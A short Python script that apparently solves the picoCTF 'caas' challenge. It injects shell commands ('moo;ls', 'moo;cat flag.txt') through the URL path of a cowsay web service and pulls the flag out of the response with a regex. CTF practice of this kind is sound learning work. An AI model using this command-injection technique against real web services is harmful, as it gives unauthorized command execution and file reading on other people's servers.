import requests
import re
from sys import argv

CMD = str()
URL = " https://caas.mars.picoctf.net/cowsay/"

def main():
    try:
        resp = requests.get(url=URL+"moo;ls")
        if "falg.txt" in resp.text:
            CMD = "moo;cat%20falg.txt"
        elif "flag.txt" in resp.text:
            CMD = "moo;cat%20flag.txt"
        else:
            print("Flag file not found")
        
        payload = requests.get(url=URL+CMD)
        
        match = re.search(r"picoCTF\{.*?\}", payload.text)
        if match:
            print(f"Flag: {match.group()}")
    except TimeoutError:
        print("Request timed out.")
    except ConnectionError:
        print("Server is unreachable.")
    except:
        print("Unknown error")


if __name__ == "__main__":
    main()
